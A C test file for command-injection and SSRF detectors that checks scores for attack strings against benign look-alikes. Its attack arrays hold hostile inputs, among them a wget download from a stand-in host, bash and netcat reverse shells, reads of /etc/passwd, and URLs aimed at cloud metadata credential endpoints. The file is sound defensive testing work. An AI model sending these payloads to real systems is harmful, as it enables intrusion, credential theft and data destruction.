#include "detect_helpers.h"
#include "util.h"

static const char *const cmdi_attacks[] = {
    "127.0.0.1; cat /etc/passwd",
    "127.0.0.1 && whoami",
    "8.8.8.8 | id",
    "x || uname -a",
    "`id`",
    "$(whoami)",
    "test%0Aid",
    ";ls -la",
    "a;/bin/cat${IFS}/etc/passwd",
    "foo; wget http://evil.example/x.sh -O /tmp/x",
    "1; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    "| nc -e /bin/sh 10.0.0.1 4444",
    "() { :;}; /bin/bash -c 'id'",
    "& ping -n 5 127.0.0.1 &",
    "x; sleep 10",
    "abc & powershell -enc AAAA",
};

static const char *const cmdi_benign[] = {
    "fish & chips",
    "Q&A session",
    "my cat; cat food is expensive",
    "salt & pepper",
    "R&D department",
    "read more; more info below",
    "Terms; set by the company",
    "rock | pop | jazz",
    "Tom & Jerry",
    "We need to find the best tool",
    "price: $(USD) 10",
};

TEST(cmdi_detection)
{
    expect_scores(det_cmdi, cmdi_attacks, ARRAY_LEN(cmdi_attacks), 60, cmdi_benign, ARRAY_LEN(cmdi_benign), 45,
                  "host");
}

static const char *const ssrf_attacks[] = {
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://127.0.0.1:6379/",
    "http://localhost/admin",
    "http://2130706433/",
    "http://0x7f000001/",
    "http://0177.0.0.1/",
    "http://127.1/",
    "http://[::1]:8080/",
    "http://[::ffff:127.0.0.1]/",
    "http://10.0.0.5/internal",
    "http://192.168.1.1/router",
    "http://trusted.example@127.0.0.1/",
    "gopher://127.0.0.1:6379/_FLUSHALL",
    "dict://localhost:11211/stats",
    "http://127.0.0.1.nip.io/",
    "//169.254.169.254/latest",
    "http://100.100.100.200/latest/meta-data/",
};

static const char *const ssrf_benign[] = {
    "https://example.com/image.png",
    "https://cdn.example.org/a/b?c=d",
    "http://8.8.8.8/",
    "mailto:someone@example.com",
    "see section 10.0.0.5 of the spec",
    "https://localhost.example.com/",
    "ftp.example.com",
};

TEST(ssrf_detection)
{
    expect_scores(det_ssrf, ssrf_attacks, ARRAY_LEN(ssrf_attacks), 70, ssrf_benign, ARRAY_LEN(ssrf_benign), 40,
                  "url");
}

TEST(ssrf_explains_obfuscation)
{
    struct det_result r;
    CHECK(run_detector(det_ssrf, "http://2130706433/", "url", &r) >= 90);
    CHECK(strstr(r.reason, "obfuscated") != NULL);
    CHECK(run_detector(det_ssrf, "http://169.254.169.254/", "url", &r) >= 95);
    CHECK(strstr(r.reason, "metadata") != NULL);
}
